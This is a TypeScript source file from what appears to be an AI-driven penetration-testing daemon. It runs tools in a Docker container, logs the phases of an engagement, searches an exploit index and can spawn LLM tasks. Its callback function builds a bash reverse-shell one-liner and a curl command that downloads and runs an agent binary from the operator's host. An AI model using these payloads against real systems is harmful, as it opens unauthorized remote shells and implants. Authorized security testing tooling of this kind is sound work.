/**
 * Real RunContext implementation for the daemon.
 * Executes commands via pk exec, emits events to DB via repo, searches knowledge base.
 */
import { execFile } from "node:child_process";
import { readFile } from "node:fs/promises";
import { networkInterfaces } from "node:os";
import {
  searchKnowledge as searchKB,
  type Repo,
  type RunContext,
  type EngagementEvent,
  type EngagementState,
  type ExecOpts,
  type ExecResult,
  type ExploitHit,
  type KnowledgeResult,
  type LlmOpts,
  type CallbackOpts,
  type CallbackInfo,
} from "@promptkiddie/core";

interface RunContextOpts {
  engagementId: string;
  target: string;
  event: EngagementEvent;
  engagement: EngagementState;
  repo: Repo;
  actionName?: string;
  containerName?: string;
  onReprioritize?: (actionName: string, priority: number) => void;
  onOutput?: (line: string) => void;
  signal?: AbortSignal;
}

export function createRunContext(opts: RunContextOpts): RunContext {
  const { engagementId, target, event, engagement, repo, actionName, onReprioritize, onOutput, signal } = opts;
  const actorLabel = actionName ?? "daemon";
  const execContainer = opts.containerName ?? process.env.PK_TOOLING_CONTAINER ?? "pk-worker";

  return {
    target,
    event,
    engagement,

    async exec(tool: string, args: string[], execOpts?: ExecOpts): Promise<ExecResult> {
      const start = Date.now();
      const cmdStr = `${tool} ${args.join(" ")}`;

      const blocked = await repo.isExecBlocked(engagementId, cmdStr, target);
      if (blocked) {
        onOutput?.(`[blocked] ${cmdStr} (failed 2+ times, skipping)`);
        return { stdout: "", stderr: "blocked by exec dedup", code: -1, durationMs: 0 };
      }

      return new Promise<ExecResult>((resolve) => {
        const proc = execFile(
          "docker",
          ["exec", "-e", "PK_EXEC=1", execContainer, tool, ...args],
          { maxBuffer: 10 * 1024 * 1024, timeout: execOpts?.timeout ?? 300000, signal },
          (err, stdout, stderr) => {
            const code = err && "code" in err && typeof err.code === "number" ? err.code : err ? 1 : 0;
            const durationMs = Date.now() - start;

            repo.recordExecOutcome(engagementId, cmdStr, target, code).catch(() => {});

            repo.logActivity({
              engagementId,
              phase: engagement.phase as "recon" | "enum" | "exploit" | "postexploit" | "report" | "scoping",
              action: `[${actorLabel}] ${tool} (${durationMs}ms, exit ${code})`,
              command: cmdStr,
              actor: "agent" as const,
            }).catch(() => {});

            resolve({ stdout: stdout ?? "", stderr: stderr ?? "", code, durationMs });
          },
        );

        if (execOpts?.stream && proc.stdout) {
          proc.stdout.on("data", (chunk: Buffer) => {
            for (const line of chunk.toString().split("\n")) {
              if (line.trim()) onOutput?.(line);
            }
          });
        }
        if (execOpts?.stream && proc.stderr) {
          proc.stderr.on("data", (chunk: Buffer) => {
            for (const line of chunk.toString().split("\n")) {
              if (line.trim()) onOutput?.(line);
            }
          });
        }

        proc.on("error", (err) => {
          resolve({ stdout: "", stderr: err.message, code: 1, durationMs: Date.now() - start });
        });
      });
    },

    async emit(type: string, payload: Record<string, unknown>): Promise<void> {
      await repo.emitEvent(engagementId, type, payload, "daemon");
    },

    async queueIntent(goal: string, payload: Record<string, unknown> = {}): Promise<boolean> {
      const round = typeof payload.round === "number" ? payload.round : Number(payload.round ?? 0);
      const rationale = typeof payload.rationale === "string" ? payload.rationale : undefined;
      const { id, inserted } = await repo.addIntent({ engagementId, goal, round, rationale });
      if (!inserted) return false;
      await repo.emitEvent(engagementId, "IntentQueued", { ...payload, id, goal }, "daemon");
      return true;
    },

    async searchExploitIndex(_product: string, _version: string): Promise<ExploitHit[]> {
      const results = await searchKB(`${_product} ${_version} CVE exploit`, { limit: 5 });
      return results
        .filter((r) => {
          const meta = r as unknown as { source: string };
          return meta.source === "pk-exploits";
        })
        .map((r) => ({
          cve: "unknown",
          product: _product,
          affected: "unknown",
          cvss: 0,
          severity: "unknown",
          source: r.source,
        }));
    },

    async searchKnowledge(query: string): Promise<KnowledgeResult[]> {
      return searchKB(query, { limit: 5 });
    },

    reprioritize(actionName: string, newPriority: number): void {
      onReprioritize?.(actionName, newPriority);
    },

    async spawnLlm(task: string, _llmOpts?: LlmOpts): Promise<string> {
      console.log(`[daemon] LLM task: ${task.slice(0, 100)}...`);
      await repo.addAgentLog({
        engagementId,
        agent: "daemon",
        phase: engagement.phase as "recon" | "enum" | "exploit" | "postexploit" | "report" | "scoping",
        message: `LLM task: ${task.slice(0, 200)}`,
        category: "llm-task",
      });
      return "Task sent to orchestrator inbox";
    },

    async discover(type: "positive" | "negative" | "attempted", category: string, summary: string, detail?: Record<string, unknown>): Promise<void> {
      await repo.addDiscovery({ engagementId, type, category, summary, detail });
    },

    async evidence(path: string, type: "screenshot" | "scan" | "output" | "file" | "flag"): Promise<void> {
      const slug = engagement.name.toLowerCase().replace(/[^a-z0-9]+/g, "-").replace(/(^-|-$)/g, "");
      const fullPath = path.startsWith("engagements/") ? path : `engagements/${slug}/${path}`;
      await repo.addEvidence({ engagementId, path: fullPath, type }).catch(() => {});
    },

    async readFile(path: string): Promise<string> {
      try {
        return await readFile(path, "utf-8");
      } catch {
        const result = await new Promise<string>((resolve) => {
          execFile(
            "docker",
            ["exec", execContainer, "cat", path],
            { maxBuffer: 5 * 1024 * 1024 },
            (err, stdout) => resolve(stdout ?? ""),
          );
        });
        return result;
      }
    },

    log(message: string): void {
      console.log(`[action] ${message}`);
      onOutput?.(message);
      repo.addAgentLog({
        engagementId,
        agent: "daemon",
        phase: engagement.phase as "recon" | "enum" | "exploit" | "postexploit" | "report" | "scoping",
        message,
        category: "progress",
      }).catch(() => {});
    },

    async callback(cbOpts?: CallbackOpts): Promise<CallbackInfo> {
      const mode = cbOpts?.mode ?? "raw";
      const port = cbOpts?.port ?? 0;
      const gleipnirUrl = process.env.PK_GLEIPNIR_URL ?? "http://localhost:6666";

      const resp = await fetch(`${gleipnirUrl}/api/listeners`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ port, mode }),
      });
      const data = await resp.json() as Record<string, unknown>;
      const allocatedPort = (data.port ?? port) as number;

      let ip = "127.0.0.1";
      const ifaces = networkInterfaces();
      for (const [name, addrs] of Object.entries(ifaces)) {
        if (!name.startsWith("tun")) continue;
        for (const a of addrs ?? []) {
          if (a.family === "IPv4") { ip = a.address; break; }
        }
      }

      let oneliner: string;
      if (mode === "agent") {
        oneliner = `curl http://${ip}:6666/api/agents/linux/amd64 -o /tmp/agent && chmod +x /tmp/agent && /tmp/agent -H ${ip} -p ${allocatedPort}`;
      } else {
        oneliner = `bash -c 'bash -i >& /dev/tcp/${ip}/${allocatedPort} 0>&1'`;
      }

      return { ip, port: allocatedPort, mode, oneliner };
    },
  };
}
